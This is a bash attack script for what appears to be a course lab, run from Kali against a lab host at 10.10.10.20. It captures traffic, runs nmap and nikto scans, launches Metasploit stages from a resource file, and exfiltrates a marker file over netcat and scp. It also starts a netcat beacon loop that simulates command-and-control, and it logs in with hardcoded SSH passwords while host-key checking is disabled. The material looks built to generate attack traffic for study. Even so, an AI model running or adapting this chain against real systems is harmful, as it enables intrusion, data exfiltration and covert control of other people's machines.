#!/bin/bash
# runs on Kali: capture, recon, web scan, vulnerability scan, foothold, post-exploitation,
# persistence, exfiltration (clear text then encrypted)
mkdir -p /home/kali/cne417/pcaps
sudo chown -R kali:kali /home/kali/cne417
command -v sshpass >/dev/null || sudo apt-get install -y sshpass >/dev/null 2>&1
echo "=== start the capture ==="
sudo pkill -INT tcpdump 2>/dev/null; sleep 2
sudo rm -f /home/kali/cne417/pcaps/part4-custom-attack.pcap
sudo tcpdump -i eth1 -w /home/kali/cne417/pcaps/part4-custom-attack.pcap -q > /tmp/part4-tcpdump.log 2>&1 &
sleep 4
echo "=== 4.1 reconnaissance: nmap -sS -sV -p- ==="
sudo nmap -sS -sV -p- -T4 -Pn 10.10.10.20 | tee /tmp/part4-nmap.txt
echo "=== 4.1b web root probe ==="
curl -s -m 10 http://10.10.10.20/ | head -15
echo "--- /drupal/"
curl -s -m 10 -o /dev/null -w "http_code=%{http_code}\n" http://10.10.10.20/drupal/
curl -s -m 10 http://10.10.10.20/drupal/ | head -10
echo "=== 4.2 nikto ==="
timeout 600 nikto -h http://10.10.10.20/ 2>&1 | tee /tmp/part4-nikto.txt
echo "=== 4.3-4.7 metasploit stages ==="
echo kali | sudo -S timeout 900 msfconsole -q -r /tmp/part4.rc
echo "=== 4.8 exfiltration of the marker file ==="
echo "CNE417_EXFIL_MARKER lab evidence $(date -u)" > /tmp/exfil-marker.txt
cat /tmp/exfil-marker.txt
( timeout 90 nc -lvnp 9001 > /tmp/exfil-received.txt 2>&1 & )
sleep 3
timeout 60 sshpass -p vagrant ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10 -o BatchMode=no -p 22 vagrant@10.10.10.20 'cat > /tmp/exfil-marker.txt' < /tmp/exfil-marker.txt
timeout 60 sshpass -p vagrant ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10 -o BatchMode=no -p 22 vagrant@10.10.10.20 'nc -w 5 10.10.10.10 9001 < /tmp/exfil-marker.txt; ls -l /tmp/exfil-marker.txt'
sleep 5
echo "--- received on kali over netcat:"; cat /tmp/exfil-received.txt
echo "--- the same file over scp (encrypted):"
timeout 60 sshpass -p vagrant scp -O -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -P 22 vagrant@10.10.10.20:/tmp/exfil-marker.txt /tmp/exfil-received-scp.txt
cat /tmp/exfil-received-scp.txt
echo "=== 4.7b second channel: the target beacons to the attacker on 4445 ==="
( timeout 120 nc -lvnp 4445 > /tmp/c2-received.txt 2>&1 & )
sleep 3
timeout 60 sshpass -p vagrant ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10 -o BatchMode=no -p 22 vagrant@10.10.10.20 "nohup bash -c 'for i in 1 2 3 4 5; do echo CNE417_C2_BEACON_\$i | nc -w 3 10.10.10.10 4445; sleep 5; done' >/dev/null 2>&1 &" ; echo "beacon_started=$?"
sleep 50
echo "--- what the c2 listener received:"; cat /tmp/c2-received.txt 2>/dev/null | head -10
echo "=== stop the capture ==="
sudo pkill -INT tcpdump; sleep 4
sudo chown kali:kali /home/kali/cne417/pcaps/part4-custom-attack.pcap
capinfos /home/kali/cne417/pcaps/part4-custom-attack.pcap
